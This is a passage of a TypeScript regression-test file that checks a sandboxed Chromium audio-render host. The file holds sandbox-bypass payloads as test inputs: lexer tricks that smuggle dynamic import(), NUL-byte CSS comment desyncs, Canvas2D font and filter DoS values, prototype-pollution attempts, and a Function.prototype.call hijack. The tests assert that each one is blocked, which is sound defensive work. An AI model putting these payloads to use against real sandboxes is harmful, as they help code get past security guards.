        // 5. Persistent Blink legacy collections reject non-configurable defines and scrub expandos across epochs.
        for (const hostColl of [document.children, document.childNodes, document.adoptedStyleSheets, navigator.plugins]) {
          let nonConfigBlocked = false;
          try {
            Object.defineProperty(hostColl, '__p65Locked', { value: 1, configurable: false });
          } catch {
            nonConfigBlocked = true;
          }
          if (!nonConfigBlocked) throw new Error('non-configurable define on persistent legacy collection was allowed');
        }
        document.children.__p65Leak = 'epoch1';
        Object.defineProperty(document.children, 'length', { configurable: true, get: () => 999 });
        document.childNodes.__p65Leak = 'epoch1';
        document.adoptedStyleSheets.__p65Leak = 'epoch1';
        document.documentElement.style.__p65Leak = 'epoch1';
        navigator.plugins.__p65Leak = 'epoch1';

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(checkRes.ok, true, `Pass 65 real Chromium check failed: ${checkRes.error ?? ""}`);

    const postReset = await host.page.evaluate(() => ({
      childrenLeak: (document.children as unknown as Record<string, unknown>).__p65Leak,
      childrenOwnLen: Object.prototype.hasOwnProperty.call(document.children, "length"),
      childrenLen: document.children.length,
      childNodesLeak: (document.childNodes as unknown as Record<string, unknown>).__p65Leak,
      adoptedLeak: (document.adoptedStyleSheets as unknown as Record<string, unknown>).__p65Leak,
      styleLeak: (document.documentElement.style as unknown as Record<string, unknown>).__p65Leak,
      pluginsLeak: (navigator.plugins as unknown as Record<string, unknown>).__p65Leak,
    }));
    assert.equal(postReset.childrenLeak, undefined, "document.children expando must be scrubbed after eval");
    assert.equal(postReset.childrenOwnLen, false, "configurable own length expando on document.children must be scrubbed");
    assert.equal(postReset.childrenLen, 1, "native document.children.length must remain intact after scrub");
    assert.equal(postReset.childNodesLeak, undefined, "document.childNodes expando must be scrubbed after eval");
    assert.equal(postReset.adoptedLeak, undefined, "document.adoptedStyleSheets expando must be scrubbed after eval");
    assert.equal(postReset.styleLeak, undefined, "documentElement.style expando must be scrubbed after eval");
    assert.equal(postReset.pluginsLeak, undefined, "navigator.plugins expando must be scrubbed after eval");
  } finally {
    await host.close();
  }
});

test("Pass 66: real Chromium render host blocks await-brace/let-literal dynamic import(), EXIF-rotated createImageBitmap imageOrientation:'none', Canvas2D setLineDash/font/gradient DoS, mouseX/voicings persistence, and host-collection prototype mutation", async () => {
  const host = await openRenderHost({ seed: 42, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");

    // Build a real 256x1 PNG with eXIf Orientation=6 (90° CW -> Chromium decodes as 1x256) and valid IDAT.
    const { deflateSync } = await import("node:zlib");
    const rawRow = Buffer.alloc(1 + 256 * 3, 0);
    const idatData = Array.from(deflateSync(rawRow));

    // Epoch 1: verify guards + EXIF-rotated createImageBitmap imageOrientation:'none' + voicings() + dataset/anchors expandos.
    const epoch1 = (await invokeRender(host.page, "check", {
      code: `
        // 1. await\\n{ L: {} /"... } and sloppy let\\ntrue\\n/ dynamic import() bypasses must be blocked.
        const q = String.fromCharCode(34);
        for (const payload of [
          'function f(await) {\\n  await\\n  {\\n    L: {} /' + q + '/.test("x"); import("data:text/javascript,1") // ' + q + '\\n  }\\n}',
          'var let = 10;\\nlet\\ntrue\\n/ (1, import("data:text\\\\x2fjavascript,1")) / 2',
        ]) {
          let blocked = false;
          try { Function(payload); } catch (e) { blocked = /Dynamic import\\(\\)/i.test(String(e)); }
          if (!blocked) throw new Error('Function() allowed Pass 66 lexer bypass: ' + payload);
        }

        // 2. mouseX/mouseY/mousex/mousey must be blocked.
        for (const mk of ['mouseX', 'mouseY', 'mousex', 'mousey']) {
          if (globalThis[mk] !== undefined) throw new Error(mk + ' was not blocked');
        }

        // 3. Unenumerated platform constructors/prototypes must be sealed, and host collections must block setPrototypeOf/__proto__.
        for (const p of [HTMLDivElement.prototype, SVGSVGElement.prototype, HTMLScriptElement.prototype]) {
          if (Object.isExtensible(p)) throw new Error('platform prototype still extensible');
        }
        let protoBlocked = false;
        try { Object.setPrototypeOf(document.body.style, { leak: 1 }); } catch { protoBlocked = true; }
        if (!protoBlocked) throw new Error('Object.setPrototypeOf(document.body.style) was not blocked');
        let dunderBlocked = false;
        try { document.body.style.__proto__ = { leak: 1 }; } catch { dunderBlocked = true; }
        if (!dunderBlocked) throw new Error('document.body.style.__proto__ mutation was not blocked');
        let datasetLockedBlocked = false;
        try { Object.defineProperty(document.body.dataset, Symbol.for('p66Locked'), { value: 1, configurable: false }); } catch { datasetLockedBlocked = true; }
        if (!datasetLockedBlocked) throw new Error('non-configurable Symbol define on dataset was not blocked');
        document.body.dataset[Symbol.for('p66Sym')] = 'epoch1';
        document.anchors.__p66Leak = 'epoch1';

        // 4. Canvas2D setLineDash, font size, and CanvasGradient.addColorStop bounds.
        const cv = document.createElement('canvas');
        cv.width = 4; cv.height = 4;
        const ctx = cv.getContext('2d');
        let dashBlocked = false;
        try { ctx.setLineDash(new Array(200).fill(1)); } catch { dashBlocked = true; }
        if (!dashBlocked) throw new Error('oversized setLineDash was not blocked');
        let fontBlocked = false;
        try { ctx.font = '100000px sans-serif'; } catch { fontBlocked = true; }
        if (!fontBlocked) throw new Error('oversized ctx.font was not blocked');
        const grad = ctx.createLinearGradient(0, 0, 4, 4);
        for (let i = 0; i < 256; i++) grad.addColorStop(i / 255, '#000');
        let stopBlocked = false;
        try { grad.addColorStop(1, '#fff'); } catch { stopBlocked = true; }
        if (!stopBlocked) throw new Error('CanvasGradient >256 stops was not blocked');

        // 5. Real Chromium createImageBitmap(blob, { imageOrientation: "none", resizeWidth: 4096 })
        //    must respect EXIF Orientation=6 and clamp to 16x4096 instead of 4096x1048576.
        const crc32 = (buf) => {
          let c = 0xffffffff;
          for (let i = 0; i < buf.length; i++) {
            c ^= buf[i];
            for (let k = 0; k < 8; k++) c = (c >>> 1) ^ (c & 1 ? 0xedb88320 : 0);
          }
          return (c ^ 0xffffffff) >>> 0;
        };
        const pngChunk = (type, data) => {
          const out = new Uint8Array(12 + data.length);
          const dv = new DataView(out.buffer);
          dv.setUint32(0, data.length);
          for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
          out.set(data, 8);
          dv.setUint32(8 + data.length, crc32(out.subarray(4, 8 + data.length)));
          return out;
        };
        const ihdr = new Uint8Array(13);
        new DataView(ihdr.buffer).setUint32(0, 256);
        new DataView(ihdr.buffer).setUint32(4, 1);
        ihdr[8] = 8; ihdr[9] = 2;
        const exif = new Uint8Array(26);
        const edv = new DataView(exif.buffer);
        exif[0] = 0x49; exif[1] = 0x49;
        edv.setUint16(2, 42, true); edv.setUint32(4, 8, true); edv.setUint16(8, 1, true);
        edv.setUint16(10, 0x0112, true); edv.setUint16(12, 3, true); edv.setUint32(14, 1, true); edv.setUint16(18, 6, true);
        const sig = new Uint8Array([137, 80, 78, 71, 13, 10, 26, 10]);
        const parts = [sig, pngChunk('IHDR', ihdr), pngChunk('eXIf', exif), pngChunk('IDAT', new Uint8Array(${JSON.stringify(idatData)})), pngChunk('IEND', new Uint8Array(0))];
        const pngBytes = new Uint8Array(parts.reduce((a, p) => a + p.length, 0));
        let off = 0;
        for (const p of parts) { pngBytes.set(p, off); off += p.length; }
        const bm = await createImageBitmap(new Blob([pngBytes], { type: 'image/png' }), { imageOrientation: 'none', resizeWidth: 4096 });
        if (bm.width !== 16 || bm.height !== 4096) throw new Error('unexpected EXIF-rotated bitmap dims: ' + bm.width + 'x' + bm.height);
        bm.close();

        // 6. Mutate voicings() state in Epoch 1 with D7 (low voicing F#3,B3,C4,E4) so an unreset
        //    Epoch 2 calling G7 would pick the low voicing (F3,A3,B3,E4) instead of default high (B3,E4,F4,A4).
        voicings('lefthand', pure('D7')).queryArc(0, 1);

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(epoch1.ok, true, `Pass 66 Chromium epoch1 failed: ${epoch1.error ?? ""}`);

    // Verify dataset Symbol expando and document.anchors expando were scrubbed.
    const postEpoch1 = await host.page.evaluate(() => ({
      datasetSym: (document.body.dataset as unknown as Record<PropertyKey, unknown>)[Symbol.for("p66Sym")],
      anchorsLeak: (document.anchors as unknown as Record<string, unknown>).__p66Leak,
    }));
    assert.equal(postEpoch1.datasetSym, undefined, "dataset Symbol expando must be scrubbed after eval");
    assert.equal(postEpoch1.anchorsLeak, undefined, "document.anchors expando must be scrubbed after eval");

    // Epoch 2: verify resetVoicings() reset lastVoicing so G7 voices to its unshifted default
    // (B3,E4,F4,A4) rather than inheriting Epoch 1's D7 voice-leading (F3,A3,B3,E4), and verify
    // note(note("c3")).s("gm_piano") reports "not a note: \"object\"" cleanly without crashing fontChecks.
    const voicingCheck = (await invokeRender(host.page, "check", {
      code: `
        const firstG7 = voicings('lefthand', pure('G7')).queryArc(0, 1).map((h) => String(h.value)).join(',');
        voicings('lefthand', pure('D7')).queryArc(0, 1);
        const afterD7 = voicings('lefthand', pure('G7')).queryArc(0, 1).map((h) => String(h.value)).join(',');
        if (!firstG7 || firstG7 === afterD7) {
          throw new Error('voicings() lastVoicing did not reset between epochs: first=' + firstG7 + ' afterD7=' + afterD7);
        }
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(voicingCheck.ok, true, `Pass 66 voicings reset check failed: ${voicingCheck.error ?? ""}`);
    const nestedNoteCheck = (await invokeRender(host.page, "check", {
      code: `note(note("c3")).s("gm_piano")`,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(nestedNoteCheck.ok, false);
    assert.match(nestedNoteCheck.error ?? "", /not a note: "object"/, "nested note object on soundfont must report clean diagnostic without String(nullProto) TypeError");
  } finally {
    await host.close();
  }
});

test("Pass 67: real Chromium blocks for (await/yield of /re/) dynamic import(), PerformanceMark/mark/measure ImageBitmap clones, Canvas2D relative font amplification, and live DOM collection / ancestorOrigins cross-epoch leaks", async () => {
  const host = await openRenderHost({ seed: 42, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const epoch1 = (await invokeRender(host.page, "check", {
      code: `
        // 1. for (await/yield ... of /re/) dynamic import() lexer bypasses must be blocked.
        const q = String.fromCharCode(34);
        for (const payload of [
          '"use strict"; function f(){ let await; for (await of /' + q + '/.test("x")?[1]:[]) return import("data:text/javascript,export const x=1"); // ' + q + ' )\\n}',
          '"use strict"; function f(){ for (let await of /' + q + '/.test("x")?[1]:[]) return import("data:text/javascript,export const x=1"); // ' + q + ' )\\n}',
          '"use strict"; function f(){ const await = {}; for (await.x of /' + q + '/.test("x")?[1]:[]) return import("data:text/javascript,export const x=1"); // ' + q + ' )\\n}',
          'function f(){ var yield; for (yield of /' + q + '/.test("x")?[1]:[]) return import("data:text/javascript,export const x=1"); // ' + q + ' )\\n}',
          'async function f(of){ for (await of / 1; false;) {} import("data:text/javascript,export const x=1") / 1; }',
        ]) {
          let blocked = false;
          try { Function(payload); } catch (e) { blocked = /Dynamic import\\(\\)/i.test(String(e)); }
          if (!blocked) throw new Error('Function() allowed Pass 67 lexer bypass: ' + payload);
        }

        // 2. PerformanceMark / performance.mark / performance.measure must not structured-clone ImageBitmap or ImageData.
        const imgData = new ImageData(4, 4);
        const bmp = await createImageBitmap(imgData);
        let pmBmpBlocked = false;
        try { new PerformanceMark('p67', { detail: bmp }); } catch { pmBmpBlocked = true; }
        if (!pmBmpBlocked) throw new Error('new PerformanceMark cloned ImageBitmap outside graphicsBudget');
        let markBmpBlocked = false;
        try { performance.mark('p67m', { detail: { bmp } }); } catch { markBmpBlocked = true; }
        if (!markBmpBlocked) throw new Error('performance.mark cloned ImageBitmap outside graphicsBudget');
        let measureImgBlocked = false;
        try { performance.measure('p67ms', { detail: [imgData] }); } catch { measureImgBlocked = true; }
        if (!measureImgBlocked) throw new Error('performance.measure cloned ImageData outside graphicsBudget');
        bmp.close();

        // 3. Canvas2D relative font units & keywords must be blocked even on a huge-fontSize canvas.
        const cv = document.createElement('canvas');
        cv.width = 4; cv.height = 4;
        cv.style.fontSize = '100000px';
        document.body.appendChild(cv);
        const ctx = cv.getContext('2d');
        for (const badFont of ['32em sans-serif', '32rem sans-serif', '3200% sans-serif', 'larger sans-serif', 'inherit']) {
          let blocked = false;
          try { ctx.font = badFont; } catch { blocked = true; }
          if (!blocked) throw new Error('Canvas2D allowed relative font: ' + badFont);
        }
        cv.remove();

        // 4. Cached live Blink DOM collections and location.ancestorOrigins must reject non-configurable defines
        //    and scrub configurable expandos across epochs.
        const col = document.getElementsByTagName('body');
        let colLockBlocked = false;
        try { Object.defineProperty(col, 'p67Locked', { value: 1, configurable: false }); } catch { colLockBlocked = true; }
        if (!colLockBlocked) throw new Error('non-configurable define on getElementsByTagName collection was not blocked');
        col.p67Leak = 'epoch1';

        const ao = location.ancestorOrigins;
        let aoLockBlocked = false;
        try { Object.defineProperty(ao, 'p67Locked', { value: 1, configurable: false }); } catch { aoLockBlocked = true; }
        if (!aoLockBlocked) throw new Error('non-configurable define on location.ancestorOrigins was not blocked');
        ao.p67Leak = 'epoch1';

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(epoch1.ok, true, `Pass 67 Chromium epoch1 failed: ${epoch1.error ?? ""}`);

    const postEpoch1 = await host.page.evaluate(() => ({
      colLeak: (document.getElementsByTagName("body") as unknown as Record<string, unknown>).p67Leak,
      aoLeak: (location.ancestorOrigins as unknown as Record<string, unknown>).p67Leak,
    }));
    assert.equal(postEpoch1.colLeak, undefined, "cached getElementsByTagName expando must be scrubbed after eval");
    assert.equal(postEpoch1.aoLeak, undefined, "location.ancestorOrigins expando must be scrubbed after eval");
  } finally {
    await host.close();
  }
});

test("Pass 70: real Chromium enforces postfix ++/-- dynamic import() blocks and cross-epoch doctype/Text/Attr NodeList, CharacterData, and Document child isolation", async () => {
  const host = await openRenderHost({ seed: 42, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const baseline = await host.page.evaluate(() => ({
      wsTextData: document.documentElement.childNodes[1]?.nodeType === 3 ? document.documentElement.childNodes[1].nodeValue : null,
      docChildCount: document.childNodes.length,
    }));

    const epoch1 = (await invokeRender(host.page, "check", {
      code: `
        // 1. Postfix ++/-- after contextual await/yield/for-of must not smuggle dynamic import().
        const sq = String.fromCharCode(39);
        const q = String.fromCharCode(34);
        for (const payload of [
          'let await = 1; await++ / 1; import(' + q + 'data:text/javascript,' + q + '); 1 / 1',
          'let yield = 1; yield++ / 1; import(' + q + 'data:text/javascript,' + q + '); 1 / 1',
          'let await = 1; await++\\n{} / ' + sq + '/; import(' + q + 'data:text/javascript,' + q + '); /' + sq + ' /',
          'let await = 1; await++\\nfunction f(){} / ' + sq + '/; import(' + q + 'data:text/javascript,' + q + '); /' + sq + ' /',
          'async function f(of) { for (await of++ / 1; 0 && import(' + q + 'data:text/javascript,' + q + '); 1 / 1) {} }',
        ]) {
          let blocked = false;
          try { Function(payload); } catch { blocked = true; }
          if (!blocked) throw new Error('Function() allowed Pass 70 lexer bypass: ' + payload);
        }

        // 2. Baseline doctype/Text/Attr .childNodes must block non-configurable defines & scrub expandos.
        const targets = [];
        if (document.doctype) targets.push(['doctype.childNodes', document.doctype.childNodes]);
        const wsText = document.documentElement.childNodes[1];
        if (wsText && wsText.nodeType === 3) targets.push(['wsText.childNodes', wsText.childNodes]);
        if (document.documentElement.attributes.length > 0) {
          targets.push(['attr.childNodes', document.documentElement.attributes[0].childNodes]);
        }
        if (targets.length < 3) throw new Error('Expected doctype, wsText, and attr baseline targets');
        for (const [name, nl] of targets) {
          let blocked = false;
          try { Object.defineProperty(nl, 'p70Locked', { value: 1, configurable: false }); } catch { blocked = true; }
          if (!blocked) throw new Error('non-configurable define allowed on ' + name);
          nl.p70Leak = 'epoch1';
        }

        // 3. Mutate baseline Text .data and append a Comment directly to document.
        wsText.data = 'p70-mutated';
        document.appendChild(document.createComment('p70-doc-comment'));

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(epoch1.ok, true, `Pass 70 Chromium epoch1 failed: ${epoch1.error ?? ""}`);

    const postEpoch1 = await host.page.evaluate(() => ({
      doctypeLeak: (document.doctype?.childNodes as unknown as Record<string, unknown> | undefined)?.p70Leak,
      wsTextLeak: (document.documentElement.childNodes[1]?.childNodes as unknown as Record<string, unknown> | undefined)?.p70Leak,
      attrLeak: (document.documentElement.attributes[0]?.childNodes as unknown as Record<string, unknown> | undefined)?.p70Leak,
      wsTextData: document.documentElement.childNodes[1]?.nodeType === 3 ? document.documentElement.childNodes[1].nodeValue : null,
      docChildCount: document.childNodes.length,
    }));
    assert.equal(postEpoch1.doctypeLeak, undefined, "doctype.childNodes expando must be scrubbed after eval");
    assert.equal(postEpoch1.wsTextLeak, undefined, "baseline Text.childNodes expando must be scrubbed after eval");
    assert.equal(postEpoch1.attrLeak, undefined, "baseline Attr.childNodes expando must be scrubbed after eval");
    assert.equal(postEpoch1.wsTextData, baseline.wsTextData, "baseline Text.data must be restored after eval");
    assert.equal(postEpoch1.docChildCount, baseline.docChildCount, "direct document Comment child must be pruned after eval");
  } finally {
    await host.close();
  }
});

test("Pass 71 (Chromium): CSS NUL-byte <style> blob:#fragment/@import bypass, Worklet seal, IIRFilterNode cap, epoch-gated rejections, and baseline DOM tree restoration", async () => {
  const host = await openRenderHost({ seed: 71, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const baseline = await host.page.evaluate(() => ({
      hasDoctype: document.doctype !== null,
      docChildren: Array.from(document.childNodes).map((n) => n.nodeName),
      htmlChildren: Array.from(document.documentElement.childNodes).map((n) => n.nodeName),
      headTagCount: document.head?.childNodes.length ?? 0,
      bodyTagCount: document.body?.childNodes.length ?? 0,
    }));

    const epoch1 = (await invokeRender(host.page, "check", {
      code: `
        // 1. CSS NUL-byte comment-stripper desync in <style> must NOT bypass blob:#fragment or @import blob: guards.
        const svgBlob = new Blob([
          '<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 16 16"><rect width="16" height="16" fill="red"/></svg>'
        ], { type: 'image/svg+xml' });
        const blobUrl = URL.createObjectURL(svgBlob);
        const st = document.createElement('style');
        let nulFragBlocked = false;
        try {
          st.textContent = 'a{x:' + String.fromCharCode(0) + 'url(/*)"*/)}div{a:"/*";background:url(' + blobUrl + '#svgView(viewBox(0,0,0.0001,0.0001)))}/**/';
        } catch { nulFragBlocked = true; }
        if (!nulFragBlocked) throw new Error('NUL-byte CSS comment-stripper bypassed blob:#fragment guard');

        let nulImportBlocked = false;
        try {
          st.textContent = 'a{x:' + String.fromCharCode(0) + 'url(/*)"*/)}div{a:"/*";}@import "' + blobUrl + '";/**/';
        } catch { nulImportBlocked = true; }
        if (!nulImportBlocked) throw new Error('NUL-byte CSS comment-stripper bypassed @import blob: guard');

        // 2. No page-visible raw DOM mutator claim global exists, and Worklet constructor/prototype are sealed.
        if ('__omnisynthClaimDomOps' in globalThis) throw new Error('__omnisynthClaimDomOps must not exist on globalThis');
        let newScriptBlocked = false;
        try { document.createElement('script'); } catch { newScriptBlocked = true; }
        if (!newScriptBlocked) throw new Error('creating new <script> must stay blocked');
        if (typeof Worklet !== 'undefined') {
          if (Object.isExtensible(Worklet)) throw new Error('Worklet constructor is extensible');
          if (Object.isExtensible(Worklet.prototype)) throw new Error('Worklet.prototype is extensible');
        }

        // 3. IIRFilterNode / createIIRFilter must cap sequence<double> at 20 elements.
        const oac = new OfflineAudioContext(1, 128, 48000);
        let genSteps = 0;
        function* hugeCoeffs() { while (true) { genSteps++; yield 1; } }
        let iirBlocked = false;
        try { oac.createIIRFilter(hugeCoeffs(), [1]); } catch { iirBlocked = true; }
        if (!iirBlocked || genSteps > 25) throw new Error('createIIRFilter failed to bound sequence<double>: ' + genSteps);

        // 4. Detach and reorder baseline DOM nodes (doctype, head, body, documentElement).
        const injectedSpan = document.createElement('span');
        document.head.appendChild(injectedSpan);
        document.body.remove();
        document.head.remove();
        document.doctype?.remove();
        document.documentElement.remove();

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(epoch1.ok, true, `Pass 71 Chromium epoch1 failed: ${epoch1.error ?? ""}`);

    const postEpoch1 = await host.page.evaluate(() => ({
      hasDoctype: document.doctype !== null,
      docChildren: Array.from(document.childNodes).map((n) => n.nodeName),
      htmlChildren: Array.from(document.documentElement?.childNodes ?? []).map((n) => n.nodeName),
      headTagCount: document.head?.childNodes.length ?? 0,
      bodyTagCount: document.body?.childNodes.length ?? 0,
      hasSpan: document.querySelector("span") !== null,
    }));
    assert.equal(postEpoch1.hasDoctype, baseline.hasDoctype, "document.doctype must be restored after eval");
    assert.deepEqual(postEpoch1.docChildren, baseline.docChildren, "document childNodes order must be restored");
    assert.deepEqual(postEpoch1.htmlChildren, baseline.htmlChildren, "html childNodes [HEAD, ..., BODY] must be restored");
    assert.equal(postEpoch1.headTagCount, baseline.headTagCount, "head baseline children must be restored");
    assert.equal(postEpoch1.bodyTagCount, baseline.bodyTagCount, "body baseline children must be restored");
    assert.equal(postEpoch1.hasSpan, false, "injected span inside detached head must be pruned");

    // 5. Synchronous rejections in createImageBitmap / HTMLImageElement.decode / decodeAudioData must be epoch-gated
    //    when an evaluation throws synchronously (no post-teardown microtask execution).
    const epoch2 = (await invokeRender(host.page, "check", {
      code: `
        createImageBitmap(new Blob(['ab'])).catch(() => { globalThis.__p71BitmapLeak = true; });
        const img = new Image();
        img.srcset = 'http://[::1';
        img.decode().catch(() => { globalThis.__p71DecodeLeak = true; });
        const oac2 = new OfflineAudioContext(1, 128, 48000);
        oac2.decodeAudioData(new ArrayBuffer(0)).catch(() => { globalThis.__p71AudioLeak = true; });
        throw new Error('intentional-abort');
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(epoch2.ok, false, "epoch2 should fail with intentional-abort");

    await new Promise((r) => setTimeout(r, 20));
    const leaks = await host.page.evaluate(async () => {
      await Promise.resolve();
      await Promise.resolve();
      const g = globalThis as unknown as Record<string, unknown>;
      return {
        bitmap: g.__p71BitmapLeak ?? false,
        imgDecode: g.__p71DecodeLeak ?? false,
        audioDecode: g.__p71AudioLeak ?? false,
      };
    });
    assert.equal(leaks.bitmap, false, "createImageBitmap synchronous rejection must not execute after eval teardown");
    assert.equal(leaks.imgDecode, false, "HTMLImageElement.decode synchronous rejection must not execute after eval teardown");
    assert.equal(leaks.audioDecode, false, "decodeAudioData synchronous rejection must not execute after eval teardown");
  } finally {
    await host.close();
  }
});

test("Pass 72 (Chromium): CSS comment token-fusion, Canvas2D font/drop-shadow adjacent tokens, and reused-page Superdough nodePools isolation", async () => {
  const host = await openRenderHost({ seed: 72, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const checkRes = (await invokeRender(host.page, "check", {
      code: `
        const c = new OffscreenCanvas(64, 64);
        const ctx = c.getContext('2d');
        for (const badFilter of [
          'drop-shadow(red/**/9999999px 0px 1024px)',
          'drop-shadow(red+9999999px 0px 1024px)',
          'drop-shadow(#000+9999999px 0px 1024px)',
        ]) {
          let blocked = false;
          try { ctx.filter = badFilter; } catch (e) { blocked = e instanceof RangeError; }
          if (!blocked) throw new Error('filter bypass not blocked: ' + badFilter);
        }
        for (const badFont of [
          'bold+999999px sans-serif',
          'italic+99999in sans-serif',
          'normal+100000em sans-serif',
          '700+99999px sans-serif',
        ]) {
          let blocked = false;
          try { ctx.font = badFont; } catch (e) { blocked = e instanceof RangeError; }
          if (!blocked) throw new Error('font bypass not blocked: ' + badFont);
        }
        ctx.font = 'bold 16px/1.5 sans-serif';
        const sheet = new CSSStyleSheet();
        let importBlocked = false;
        try {
          await sheet.replace('@import/**/url("https://example.com/a.css");');
        } catch (e) {
          importBlocked = e instanceof RangeError;
        }
        if (!importBlocked) throw new Error('CSSStyleSheet.replace @import/**/ bypass not blocked');
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(checkRes.ok, true, `Pass 72 Chromium CSS/Canvas2D check failed: ${checkRes.error ?? ""}`);

    // Reused render page: two consecutive renders using BiquadFilterNode (.lpf) must both succeed
    // with zero skipped voices (proving Superdough nodePools no longer reuses stale OfflineAudioContext filters).
    const r1 = (await invokeRender(host.page, "renderStrudel", {
      id: "p72-1",
      code: `s("sine").lpf(800)`,
      seconds: 0.25,
      sampleRate: 24000,
      seed: 72,
    })) as { ok: boolean; error?: string | null; skippedVoices?: number };
    assert.equal(r1.ok, true, `Pass 72 reused-page render 1 failed: ${r1.error ?? ""}`);
    assert.equal(r1.skippedVoices ?? 0, 0, "render 1 must not skip voices");

    const r2 = (await invokeRender(host.page, "renderStrudel", {
      id: "p72-2",
      code: `s("sine").lpf(800)`,
      seconds: 0.25,
      sampleRate: 24000,
      seed: 72,
    })) as { ok: boolean; error?: string | null; skippedVoices?: number };
    assert.equal(r2.ok, true, `Pass 72 reused-page render 2 failed: ${r2.error ?? ""}`);
    assert.equal(r2.skippedVoices ?? 0, 0, "render 2 on reused page must not hit InvalidAccessError from stale nodePools filters");
  } finally {
    await host.close();
  }
});

test("Pass 73 (Chromium): SVG revoked-blob/whitespace drawImage & createPattern/createImageBitmap scale guards, AudioBufferSourceNode disconnect buffer detach, supersaw worklet render, and AI/Performance lockdown", async () => {
  const host = await openRenderHost({ seed: 73, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const checkRes = (await invokeRender(host.page, "check", {
      code: `
        const svgMarkup = '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10" fill="red"/></svg>';

        // 1. Space-prefixed data: image/svg+xml must enforce MAX_SVG_TRANSFORM_SCALE in drawImage,
        //    createPattern, and createImageBitmap.
        const imgSpace = new Image();
        imgSpace.src = 'data: image/svg+xml,' + encodeURIComponent(svgMarkup);
        await imgSpace.decode();

        const cv = new OffscreenCanvas(64, 64);
        const ctx = cv.getContext('2d');
        let spaceDrawBlocked = false;
        try { ctx.drawImage(imgSpace, 0, 0, 1, 1, 0, 0, 1000, 1000); } catch (e) { spaceDrawBlocked = e instanceof RangeError; }
        if (!spaceDrawBlocked) throw new Error('space-prefixed data: SVG drawImage magnification was not blocked');

        let patBlocked = false;
        try { ctx.createPattern(imgSpace, 'repeat'); } catch (e) { patBlocked = e instanceof RangeError; }
        if (!patBlocked) throw new Error('createPattern(svgImg) was not blocked');

        let bm2Blocked = false;
        try { await createImageBitmap(imgSpace, { resizeWidth: 4096, resizeHeight: 4096 }); } catch (e) { bm2Blocked = e instanceof RangeError; }
        if (!bm2Blocked) throw new Error('createImageBitmap(svgImg, { resizeWidth: 4096 }) was not blocked');

        let bm6Blocked = false;
        try { await createImageBitmap(imgSpace, 0, 0, 1, 1, { resizeWidth: 1000, resizeHeight: 1000 }); } catch (e) { bm6Blocked = e instanceof RangeError; }
        if (!bm6Blocked) throw new Error('createImageBitmap(svgImg, crop, { resizeWidth: 1000 }) was not blocked');

        // 2. Revoked blob: SVG URL must remain treated as SVG after URL.revokeObjectURL().
        const svgBlobUrl = URL.createObjectURL(new Blob([svgMarkup], { type: 'image/svg+xml' }));
        const imgBlob = new Image();
        imgBlob.src = svgBlobUrl;
        await imgBlob.decode();
        URL.revokeObjectURL(svgBlobUrl);
        let revokedDrawBlocked = false;
        try { ctx.drawImage(imgBlob, 0, 0, 1, 1, 0, 0, 1000, 1000); } catch (e) { revokedDrawBlocked = e instanceof RangeError; }
        if (!revokedDrawBlocked) throw new Error('revoked SVG blob: URL drawImage magnification was not blocked');

        // 3. Real Chromium AudioBufferSourceNode.disconnect() clears .buffer = null after start().
        const oac = new OfflineAudioContext(1, 256, 24000);
        const buf = oac.createBuffer(1, 256, 24000);
        const src = oac.createBufferSource();
        src.buffer = buf;
        src.connect(oac.destination);
        src.start(0);
        src.disconnect();
        if (src.buffer !== null) throw new Error('AudioBufferSourceNode.disconnect() did not detach .buffer = null');

        // 4. WebNN / Built-in AI / shape detection globals and Performance.measureUserAgentSpecificMemory locked.
        for (const k of ['FaceDetector', 'TextDetector', 'ImageCapture', 'ML', 'LanguageModel', 'ai']) {
          if (globalThis[k] !== undefined) throw new Error('Expected blocked global ' + k);
        }
        if (typeof performance.measureUserAgentSpecificMemory === 'function') {
          let memBlocked = false;
          try { performance.measureUserAgentSpecificMemory(); } catch { memBlocked = true; }
          if (!memBlocked) throw new Error('performance.measureUserAgentSpecificMemory was not blocked');
        }
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(checkRes.ok, true, `Pass 73 Chromium check failed: ${checkRes.error ?? ""}`);

    // 5. Generalized StoppableProcessor in WORKLET_LOCKDOWN_PRELUDE renders supersaw cleanly in real Chromium.
    const r = (await invokeRender(host.page, "renderStrudel", {
      id: "p73-supersaw",
      code: `s("supersaw").note("c3").unison(8)`,
      seconds: 0.25,
      sampleRate: 24000,
      seed: 73,
    })) as { ok: boolean; error?: string | null; skippedVoices?: number };
    assert.equal(r.ok, true, `Pass 73 supersaw render failed: ${r.error ?? ""}`);
    assert.equal(r.skippedVoices ?? 0, 0, "supersaw render must not skip voices");
  } finally {
    await host.close();
  }
});

test("Pass 74 (Chromium): AudioWorkletNode MessagePort close/transfer lockdown and hardened StoppableProcessor teardown across reused CLI evals", async () => {
  const host = await openRenderHost({ seed: 74, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const checkRes = (await invokeRender(host.page, "check", {
      code: `
        const oac = new OfflineAudioContext(1, 1024, 24000);
        const modSrc = [
          'let leakedOrig = null;',
          'const origCall = Function.prototype.call;',
          'Function.prototype.call = function(...a) { leakedOrig = this; return origCall.apply(this, a); };',
